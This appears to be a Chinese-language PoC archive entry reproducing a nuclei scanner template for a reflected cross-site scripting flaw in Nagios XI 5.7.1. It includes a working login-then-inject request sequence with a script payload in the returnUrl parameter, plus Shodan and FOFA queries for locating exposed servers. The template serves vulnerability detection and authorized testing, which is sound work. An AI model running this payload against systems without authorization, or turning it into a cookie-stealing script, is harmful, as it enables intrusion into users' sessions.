---
title: 'nagios-xi-xss: Nagios XI 5.7.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: nagios
product: Nagios XI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nagios/nagios-xi-xss.yaml
biupoc_url: https://poc.biu.life/ti/051j7QCjag0lj3leKmE9Kjaqxi3vLxdZFTjkPuA8H393bTsk3kUeHz0ni9GWgrKIqjXn1zV2w33QtZLZokamUvlQqiZh4FVpnw
references:
- https://github.com/EmreOvunc/Nagios-XI-Reflected-XSS
- https://nvd.nist.gov/vuln/detail/CVE-2020-23992
- https://support.nagios.com/forum/viewtopic.php?t=34574
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:XSS:NAGIOS-XI-XSS.html
- https://www.exploit-db.com/exploits/49449
- https://raxis.com/blog/cve-2021-38156/
- https://www.nagios.com/security-disclosures/
---

# nagios-xi-xss: Nagios XI 5.7.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/051j7QCjag0lj3leKmE9Kjaqxi3vLxdZFTjkPuA8H393bTsk3kUeHz0ni9GWgrKIqjXn1zV2w33QtZLZokamUvlQqiZh4FVpnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Nagios XI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A reflected cross-site scripting (XSS) in Nagios XI 5.7.1 can result in an attacker performing malicious actions to users who open a maliciously crafted link or third-party web page.

## PoC

```yaml
id: nagios-xi-xss

info:
  name: Nagios XI 5.7.1 - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    A reflected cross-site scripting (XSS) in Nagios XI 5.7.1 can result in an attacker performing malicious actions to users who open a maliciously crafted link or third-party web page.
  reference:
    - https://github.com/EmreOvunc/Nagios-XI-Reflected-XSS?tab=readme-ov-file
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-79
    epss-score: 0.07062
    epss-percentile: 0.94141
    cpe: cpe:2.3:a:nagios:nagios_xi:*:*:*:*:*:*:*:*
  metadata:
    max-request: 3
    vendor: nagios
    product: nagios_xi
    shodan-query: http.favicon.hash:1460499495
    fofa-query: icon_hash="1460499495"
  tags: nagios,nagiosxi,xss,authenticated,vuln

http:
  - raw:
      - |
        GET /nagioslogserver/login HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /nagioslogserver/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        csrf_ls={{csrf}}&username={{username}}&password={{password}}

      - |
        GET /nagioslogserver/includes/components/ccm/?cmd=modify&id=1&page=1&returnUrl=%22%3C/script%3E%3Cscript%3Ealert(document.domain)%3C/script%3E&type=host HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - '"</script><script>alert(document.domain)</script>'
          - '>Cancel</a>'
        condition: and

      - type: word
        part: header_3
        words:
          - text/html

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: csrf
        part: body
        group: 1
        regex:
          - "name=['\"]csrf_ls['\"] value=['\"](.*)['\"](.*)>"
        internal: true
# digest: 4b0a00483046022100e3a0a451fd1c67c99b48f031df991264024f1b716743ff4ac85b04d8775dfdb6022100a5053639848ae610b9252e05cd829d18fa025d1fa7e5517e0d1eda247e30486f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nagios-xi-xss-nagios-xi-5-7-1-cross-site-scripting.yaml`](../../pocs/2025/2025_nagios-xi-xss-nagios-xi-5-7-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nagios/nagios-xi-xss.yaml
- https://github.com/EmreOvunc/Nagios-XI-Reflected-XSS
- https://nvd.nist.gov/vuln/detail/CVE-2020-23992
- https://support.nagios.com/forum/viewtopic.php?t=34574
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:XSS:NAGIOS-XI-XSS.html
- https://www.exploit-db.com/exploits/49449
- https://raxis.com/blog/cve-2021-38156/
- https://www.nagios.com/security-disclosures/
